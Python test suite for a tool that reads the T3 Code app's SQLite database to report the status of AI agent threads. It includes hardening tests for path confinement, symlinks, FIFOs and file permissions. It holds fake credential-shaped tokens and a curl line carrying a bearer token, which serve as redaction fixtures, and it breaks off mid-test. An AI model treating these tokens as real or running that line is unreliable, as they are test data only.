#!/usr/bin/env python3
"""Hermetic tests for T3 Code thread discovery, status inference, focus/kill, and confinement."""

import importlib.util
import json
import os
import shutil
import sqlite3
import tempfile
import threading
import time
import unittest
from datetime import datetime, timezone
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
spec = importlib.util.spec_from_file_location("agent_ctl_t3_test", os.path.join(ROOT, "agent_ctl.py"))
assert spec and spec.loader
ac = importlib.util.module_from_spec(spec)
spec.loader.exec_module(ac)


def _iso(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def _private_home_or_skip() -> str:
    """A writable $HOME owned by this uid, or a loud host-capability skip.

    The T3 reader validates the fixture's ancestor chain from the database up
    to `$HOME`, so the fixture must live under a private, user-owned home. A
    read-only or foreign-owned home cannot exercise that guard; that is a host
    limitation, not a product regression.
    """
    home = os.path.expanduser("~")
    try:
        st = os.stat(home)
    except OSError as exc:
        raise unittest.SkipTest(
            f"T3 trust tests need a writable private $HOME; cannot stat {home!r}: {exc}")
    if st.st_uid != os.getuid():
        raise unittest.SkipTest(
            "T3 trust tests need a $HOME owned by this uid; "
            f"{home!r} is uid {st.st_uid}, current uid {os.getuid()}")
    if not os.access(home, os.W_OK | os.X_OK):
        raise unittest.SkipTest(
            "T3 trust tests create a 0700 fixture under $HOME and walk its ancestors; "
            f"{home!r} is not writable (no live agents or hyprctl needed for this suite)")
    return home


def _create_t3_db(path: str) -> sqlite3.Connection:
    conn = sqlite3.connect(path)
    conn.executescript(
        """
        CREATE TABLE projection_projects (
            project_id TEXT PRIMARY KEY,
            title TEXT NOT NULL,
            workspace_root TEXT NOT NULL,
            scripts_json TEXT NOT NULL DEFAULT '[]',
            created_at TEXT NOT NULL DEFAULT '',
            updated_at TEXT NOT NULL DEFAULT '',
            deleted_at TEXT
        );
        CREATE TABLE orchestration_v2_projection_threads (
            thread_id TEXT PRIMARY KEY,
            project_id TEXT NOT NULL,
            title TEXT NOT NULL,
            default_provider TEXT NOT NULL,
            runtime_mode TEXT NOT NULL DEFAULT 'full-access',
            interaction_mode TEXT NOT NULL DEFAULT 'default',
            active_provider_thread_id TEXT,
            created_at TEXT NOT NULL,
            updated_at TEXT NOT NULL,
            archived_at TEXT,
            deleted_at TEXT,
            payload_json TEXT NOT NULL
        );
        CREATE TABLE orchestration_v2_projection_runs (
            run_id TEXT PRIMARY KEY,
            thread_id TEXT NOT NULL,
            ordinal INTEGER NOT NULL,
            provider TEXT NOT NULL,
            provider_thread_id TEXT,
            status TEXT NOT NULL,
            requested_at TEXT NOT NULL,
            completed_at TEXT,
            payload_json TEXT NOT NULL
        );
        CREATE TABLE orchestration_v2_projection_provider_sessions (
            provider_session_id TEXT PRIMARY KEY,
            thread_id TEXT,
            provider TEXT NOT NULL,
            status TEXT NOT NULL,
            model TEXT,
            updated_at TEXT NOT NULL,
            payload_json TEXT NOT NULL,
            driver TEXT
        );
        CREATE TABLE orchestration_v2_projection_runtime_requests (
            runtime_request_id TEXT PRIMARY KEY,
            thread_id TEXT NOT NULL,
            node_id TEXT NOT NULL DEFAULT '',
            provider_turn_id TEXT,
            kind TEXT NOT NULL,
            status TEXT NOT NULL,
            created_at TEXT NOT NULL,
            resolved_at TEXT,
            payload_json TEXT NOT NULL
        );
        CREATE TABLE orchestration_v2_projection_turn_items (
            turn_item_id TEXT PRIMARY KEY,
            thread_id TEXT NOT NULL,
            run_id TEXT,
            node_id TEXT,
            provider_thread_id TEXT,
            provider_turn_id TEXT,
            parent_item_id TEXT,
            ordinal INTEGER NOT NULL,
            type TEXT NOT NULL,
            status TEXT NOT NULL,
            updated_at TEXT NOT NULL,
            payload_json TEXT NOT NULL
        );
        """
    )
    os.chmod(path, 0o600)
    return conn


class TestT3StateReader(unittest.TestCase):
    def setUp(self):
        self.home = _private_home_or_skip()
        self.base = tempfile.mkdtemp(prefix="t3-agent-test-", dir=self.home)
        os.chmod(self.base, 0o700)
        self.addCleanup(shutil.rmtree, self.base, True)
        self.db_path = os.path.join(self.base, "statev2.sqlite")
        self.now = 1796133600.0
        self.t3_win = {
            "address": "0x555ea1d4bd60",
            "class": "com.t3tools.T3Code",
            "initialClass": "com.t3tools.T3Code",
            "initialTitle": "T3 Code (Beta)",
            "title": "agent-orchestr / Fix T3 status",
            "workspace": {"id": 2, "name": "2"},
            "pid": 4200,
            "focusHistoryID": 0,
        }

    def test_running_waiting_completed_idle_error_and_filtering(self):
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "agent-orchestr", "/home/alberto/repo/agent-orchestr"),
        )
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p2", "live-scores", "/home/alberto/repo/live-scores"),
        )

        # 1. Working thread with running command tool
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                "t-working", "p1", "Fix T3 status", "antigravity",
                _iso(self.now - 120), _iso(self.now - 2),
                json.dumps({
                    "branch": "main",
                    "modelSelection": {"instanceId": "antigravity", "model": "gemini-4-neon"},
                    "lineage": {"parentThreadId": None, "relationshipToParent": None},
                    "settledAt": None,
                }),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                "r-working", "t-working", 1, "antigravity", "running",
                _iso(self.now - 60), None,
                json.dumps({"modelSelection": {"model": "gemini-4-neon"}}),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                "ti-1", "t-working", "r-working", 10, "command_execution", "running", _iso(self.now - 1),
                json.dumps({"title": "Ran command", "input": "pytest -q"}),
            ),
        )

        # 2. Waiting thread (run is running, pending user_input request + waiting item)
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                "t-waiting", "p2", "Add basketball scores", "opencode",
                _iso(self.now - 300), _iso(self.now - 5),
                json.dumps({
                    "branch": "feat/bball",
                    "modelSelection": {"instanceId": "opencode", "model": "opendesign/deepseek-v4.1-flash"},
                    "settledAt": None,
                }),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                "r-waiting", "t-waiting", 1, "opencode", "running",
                _iso(self.now - 200), None,
                json.dumps({"modelSelection": {"model": "opendesign/deepseek-v4.1-flash"}}),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runtime_requests(runtime_request_id, thread_id, kind, status, created_at, resolved_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("req-1", "t-waiting", "user_input", "pending", _iso(self.now - 5), None, "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                "ti-2", "t-waiting", "r-waiting", 20, "user_input_request", "waiting", _iso(self.now - 5),
                json.dumps({"questions": [{"header": "League", "question": "Use ESPN or API-Sports?"}]}),
            ),
        )

        # 3. Recently completed unsettled thread
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                "t-done", "p1", "Refactor parser", "pi",
                _iso(self.now - 600), _iso(self.now - 120),
                json.dumps({"branch": "main", "settledAt": None}),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-done", "t-done", 1, "pi", "completed", _iso(self.now - 300), _iso(self.now - 120), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                "ti-3", "t-done", "r-done", 30, "assistant_message", "completed", _iso(self.now - 120),
                json.dumps({"text": "Updated parser and added 4 unit tests.\nAll green."}),
            ),
        )

        # 4. Warm dedicated session on settled thread -> idle
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                "t-warm-idle", "p1", "Settled warm thread", "claude",
                _iso(self.now - 900), _iso(self.now - 300),
                json.dumps({"settledAt": _iso(self.now - 250)}),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-warm", "t-warm-idle", 1, "claude", "completed", _iso(self.now - 400), _iso(self.now - 300), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_provider_sessions(provider_session_id, thread_id, provider, status, updated_at, payload_json, driver) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("provider-session:claude:thread:t-warm-idle:1", "t-warm-idle", "claude", "ready", _iso(self.now - 300), "{}", "claude"),
        )

        # 5. Subagent thread (must be excluded even with active run)
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                "thread:subagent:abc", "p2", "Security review", "opencode",
                _iso(self.now - 10), _iso(self.now - 1),
                json.dumps({"lineage": {"parentThreadId": "t-waiting", "relationshipToParent": "subagent"}}),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-sub", "thread:subagent:abc", 1, "opencode", "running", _iso(self.now - 10), None, "{}"),
        )

        # 6. Old completed unsettled thread (> 30 min, stopped session -> excluded)
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            (
                "t-old", "p1", "Ancient thread", "codex",
                _iso(self.now - 7200), _iso(self.now - 3600),
                json.dumps({"settledAt": None}),
            ),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-old", "t-old", 1, "codex", "completed", _iso(self.now - 4000), _iso(self.now - 3600), "{}"),
        )

        # 7. Archived running thread (must be excluded)
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, archived_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("t-arch", "p1", "Archived", "codex", _iso(self.now - 10), _iso(self.now - 5), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-arch", "t-arch", 1, "codex", "running", _iso(self.now - 10), None, "{}"),
        )

        # 8. Failed unsettled thread -> error
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-err", "p1", "Broken build", "codex", _iso(self.now - 60), _iso(self.now - 30), json.dumps({"settledAt": None})),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-err", "t-err", 1, "codex", "failed", _iso(self.now - 60), _iso(self.now - 30), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-err", "t-err", "r-err", 1, "error", "failed", _iso(self.now - 30), json.dumps({"failure": {"message": "Rate limit exceeded"}})),
        )

        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, t3_win=self.t3_win, t3_pid=4200, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        by_id = {c["pane_id"]: c for c in cards}
        self.assertEqual(
            set(by_id.keys()),
            {"t3:t-working", "t3:t-waiting", "t3:t-done", "t3:t-warm-idle", "t3:t-err"},
        )

        working = by_id["t3:t-working"]
        self.assertEqual(working["status"], "working")
        self.assertEqual(working["agent"], "agy")
        self.assertEqual(working["agent_display"], "Agy")
        self.assertEqual(working["origin"], "t3")
        self.assertEqual(working["detail"], "Running: pytest -q")
        self.assertEqual(working["repo"], "agent-orchestr")
        self.assertEqual(working["model"], "gemini-4-neon")
        self.assertTrue(working["focused"])
        self.assertTrue(working["can_focus"])
        self.assertFalse(working["can_control"])

        waiting = by_id["t3:t-waiting"]
        self.assertEqual(waiting["status"], "waiting")
        self.assertTrue(waiting["has_question"])
        self.assertEqual(waiting["agent"], "opencode")
        self.assertEqual(waiting["detail"], "League: Use ESPN or API-Sports?")
        self.assertEqual(waiting["tab"], "feat/bball")
        self.assertEqual(waiting["repo"], "live-scores")

        done = by_id["t3:t-done"]
        self.assertEqual(done["status"], "completed")
        self.assertEqual(done["agent"], "pi")
        self.assertEqual(done["detail"], "Updated parser and added 4 unit tests.")

        idle = by_id["t3:t-warm-idle"]
        self.assertEqual(idle["status"], "idle")
        self.assertEqual(idle["agent"], "claude")

        err = by_id["t3:t-err"]
        self.assertEqual(err["status"], "error")
        self.assertEqual(err["detail"], "Rate limit exceeded")

    def test_secrets_are_redacted_in_t3_title_and_detail(self):
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-sec", "p1", "Debug key sk-ant-api03-secretvalue1234567890abcdef", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-sec", "t-sec", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-sec", "t-sec", "r-sec", 1, "command_execution", "running", _iso(self.now - 1),
             json.dumps({"title": "Ran command", "input": "curl -H 'Authorization: Bearer ghp_1234567890abcdefghijklmnopqrstuvwxyz' https://example.com"})),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual(len(cards), 1)
        self.assertNotIn("secretvalue1234567890", cards[0]["title"])
        self.assertNotIn("ghp_1234567890", cards[0]["detail"])

    def test_detail_path_is_redacted_independently_of_extract_first_line(self):
        """A file-change detail is built from a raw payload field, not extract_first_line().

        That path is not redacted upstream, so this asserts the collector's own
        redact_secrets() on the way to the UI.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-sec2", "p1", "Debug token", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-sec2", "t-sec2", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-sec2", "t-sec2", "r-sec2", 1, "file_change", "running", _iso(self.now - 1),
             json.dumps({"fileName": "sk-ant-api03-abcdefghijklmnopqrstuvwxyz.env"})),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual(len(cards), 1)
        self.assertIn("Editing", cards[0]["detail"])
        self.assertNotIn("abcdefghijklmnopqrstuvwxyz", cards[0]["detail"])

    def test_env_root_outside_home_is_ignored(self):
        """$T3CODE_HOME must not widen to a sibling that merely shares a prefix.

        The sibling's DB is the ONLY one that exists, so if the guard is deleted
        the lookahead finds it and the test fails.
        """
        sibling = self.base + "-evil"
        os.makedirs(os.path.join(sibling, "userdata"), mode=0o700, exist_ok=True)
        self.addCleanup(shutil.rmtree, sibling, True)
        os.chmod(sibling, 0o700)
        conn = _create_t3_db(os.path.join(sibling, "userdata", "statev2.sqlite"))
        conn.close()

        with mock.patch.dict(os.environ, {"T3CODE_HOME": sibling}, clear=False):
            self.assertIsNone(ac.t3_state_db_path(home=self.base))

    def test_env_root_equal_to_home_is_ignored(self):
        """`real_decl != base` keeps $T3CODE_HOME from naming $HOME itself."""
        userdata = os.path.join(self.base, "userdata")
        os.makedirs(userdata, mode=0o700)
        conn = _create_t3_db(os.path.join(userdata, "statev2.sqlite"))
        conn.close()

        with mock.patch.dict(os.environ, {"T3CODE_HOME": self.base}, clear=False):
            # $HOME/userdata is not the declared layout; only the .t3 default is.
            self.assertIsNone(ac.t3_state_db_path(home=self.base))

    def test_env_root_inside_home_is_accepted(self):
        """The same env override, placed inside the home, is honoured."""
        userdata = os.path.join(self.base, "t3state", "userdata")
        os.makedirs(userdata, mode=0o700)
        conn = _create_t3_db(os.path.join(userdata, "statev2.sqlite"))
        conn.close()

        with mock.patch.dict(os.environ, {"T3CODE_HOME": os.path.join(self.base, "t3state")}, clear=False):
            found = ac.t3_state_db_path(home=self.base)
        self.assertEqual(found, os.path.realpath(os.path.join(userdata, "statev2.sqlite")))

    def test_db_must_be_owned_by_this_user(self):
        """A file owned by a foreign uid is refused even inside a trusted root.

        The ancestor trust list is pinned to OUR uid here so the chain walk
        passes and only the leaf-ownership guard can reject the file.
        """
        conn = _create_t3_db(self.db_path)
        conn.close()
        self.assertIsNone(
            ac._validate_t3_db_file(
                self.db_path, self.base, uid=os.getuid() + 1,
                ancestor_uids=(os.getuid(), 0),
            )
        )

    def test_group_writable_db_is_refused(self):
        """A group/other-writable DB can be swapped by a third party; refuse it."""
        conn = _create_t3_db(self.db_path)
        conn.close()
        os.chmod(self.db_path, 0o666)
        self.assertIsNone(ac._validate_t3_db_file(self.db_path, self.base))

    def test_path_outside_trust_root_is_refused(self):
        """realpath must land inside the trust root, even when the leaf is fine."""
        other = os.path.join(self.base, "other")
        os.makedirs(other, mode=0o700)
        outside = os.path.join(other, "statev2.sqlite")
        conn = _create_t3_db(outside)
        conn.close()
        os.chmod(other, 0o700)
        self.assertIsNone(ac._validate_t3_db_file(outside, os.path.join(self.base, "nowhere")))

    def test_writable_ancestor_directory_is_refused(self):
        """A group-writable ancestor could redirect the validated path; refuse it."""
        nested = os.path.join(self.base, "nested")
        os.makedirs(nested, mode=0o777)
        os.chmod(nested, 0o777)
        target = os.path.join(nested, "statev2.sqlite")
        conn = _create_t3_db(target)
        conn.close()
        os.chmod(target, 0o600)
        self.assertIsNone(ac._validate_t3_db_file(target, self.base))

    def test_lineage_subagent_thread_is_excluded(self):
        """A subagent thread is filtered by lineage even when its id has no prefix."""
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-child-1", "p1", "Child review", "claude", _iso(self.now - 10), _iso(self.now - 1),
             json.dumps({"lineage": {"parentThreadId": "t-parent", "relationshipToParent": "subagent"}})),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-child", "t-child-1", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual([c["pane_id"] for c in cards], [])

    def test_symlink_and_fifo_db_are_refused(self):
        real = os.path.join(self.base, "real.sqlite")
        conn = _create_t3_db(real)
        conn.close()
        link = os.path.join(self.base, "link.sqlite")
        os.symlink(real, link)
        ok, cards = ac.read_t3_agents(db_path=link, now=self.now, trust_root=self.base)
        self.assertFalse(ok)
        self.assertEqual(cards, [])

        fifo = os.path.join(self.base, "fifo.sqlite")
        os.mkfifo(fifo)
        observed = []
        worker = threading.Thread(
            target=lambda: observed.append(ac.read_t3_agents(db_path=fifo, now=self.now, trust_root=self.base)),
            daemon=True,
        )
        worker.start()
        worker.join(2.0)
        self.assertFalse(worker.is_alive(), "FIFO DB path wedged the T3 reader")
        self.assertEqual(observed, [(False, [])])

    def test_every_agent_controlled_card_field_is_redacted(self):
        """cwd, repo, tab and model come from another app's DB, so they must be redacted too."""
        conn = _create_t3_db(self.db_path)
        secret = "ghp_abcdefghijklmnopqrstuvwxyz1234"
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", f"proj-{secret}", f"/work/{secret}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-leak", "p1", "", "claude", _iso(self.now - 10), _iso(self.now - 1),
             json.dumps({
                 "branch": f"fix/{secret}",
                 "worktreePath": f"/work/{secret}/src",
                 "modelSelection": {"model": f"claude-{secret}"},
             })),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-leak", "t-leak", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual(len(cards), 1)
        card = cards[0]
        for field in ("title", "detail", "cwd", "repo", "tab", "model"):
            self.assertNotIn("abcdefghijklmnopqrstuvwxyz", str(card.get(field) or ""),
                             f"{field} leaked a credential: {card.get(field)!r}")

    def test_non_string_payload_fields_do_not_drop_the_card(self):
        """A number where a string belongs must degrade the detail, not the card."""
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        # A waiting thread whose question header is a number, and a working
        # thread whose tool title is a number. The old code called .strip() on
        # both and the AttributeError deleted the whole card.
        for tid, run_status in (("t-bad-wait", "running"), ("t-bad-work", "running")):
            conn.execute(
                "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?)",
                (tid, "p1", f"Healthy {tid}", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
            )
            conn.execute(
                "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (f"r-{tid}", tid, 1, "claude", run_status, _iso(self.now - 10), None, "{}"),
            )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-wait", "t-bad-wait", "r-t-bad-wait", 1, "user_input_request", "waiting", _iso(self.now - 1),
             json.dumps({"questions": [{"header": 42}]})),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_turn_items(turn_item_id, thread_id, run_id, ordinal, type, status, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("ti-work", "t-bad-work", "r-t-bad-work", 1, "command_execution", "running", _iso(self.now - 1),
             json.dumps({"title": 5, "input": {"command": 7}})),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual(
            sorted(c["pane_id"] for c in cards),
            ["t3:t-bad-wait", "t3:t-bad-work"],
            "a malformed payload must not delete the card",
        )

    def test_stale_idle_session_is_not_a_warm_card(self):
        """A session idle for a day is not 'warm'; a crashed install must not leave a permanent card."""
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-cold", "p1", "Crashed install", "claude",
             _iso(self.now - 90000), _iso(self.now - 86400), json.dumps({"settledAt": _iso(self.now - 86390)})),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-cold", "t-cold", 1, "claude", "completed", _iso(self.now - 90000), _iso(self.now - 86400), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_provider_sessions(provider_session_id, thread_id, provider, status, updated_at, payload_json, driver) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("provider-session:claude:thread:t-cold:1", "t-cold", "claude", "ready",
             _iso(self.now - 86400), "{}", "claude"),
        )
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertTrue(ok)
        self.assertEqual([c["pane_id"] for c in cards], [])

    def test_other_app_with_a_t3_named_data_dir_is_not_t3(self):
        """Only a real T3 executable may claim a --user-data-dir profile."""
        self.assertFalse(ac.is_t3_process("/usr/lib/electron/electron --user-data-dir=/home/u/.config/t3code"))
        self.assertFalse(ac.is_t3_server_process("/usr/bin/code --user-data-dir=/tmp/t3code-other"))
        self.assertTrue(ac.is_t3_process("/opt/t3code/t3code --user-data-dir=/home/u/.t3"))

    def test_schema_drift_is_reported_as_unreadable_not_as_an_empty_read(self):
        """If every candidate thread errors, the caller must get the fallback, not a clean empty read."""
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
            ("t-drift", "p1", "Drifted", "claude", _iso(self.now - 10), _iso(self.now - 1), "{}"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_runs(run_id, thread_id, ordinal, provider, status, requested_at, completed_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("r-drift", "t-drift", 1, "claude", "running", _iso(self.now - 10), None, "{}"),
        )
        conn.commit()
        # A rename the collector does not know about: its LEFT JOIN target is gone.
        conn.execute("ALTER TABLE projection_projects RENAME TO projects_v3;")
        conn.commit()
        conn.close()

        ok, cards = ac.read_t3_agents(db_path=self.db_path, now=self.now, trust_root=self.base)
        self.assertFalse(ok, "a read where every thread errored is not a clean read")
        self.assertEqual(cards, [])

    def test_stale_waiting_request_does_not_latch_a_running_thread(self):
        """A pending request older than the completion window must not pin 'waiting'.

        The request's run_id is the CURRENT one here, so run-scoping cannot
        catch it: only the age bound can.
        """
        conn = _create_t3_db(self.db_path)
        conn.execute(
            "INSERT INTO projection_projects(project_id, title, workspace_root) VALUES (?, ?, ?)",
            ("p1", "app", "/home/alberto/repo/app"),
        )
        conn.execute(
            "INSERT INTO orchestration_v2_projection_threads(thread_id, project_id, title, default_provider, created_at, updated_at, payload_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?)",
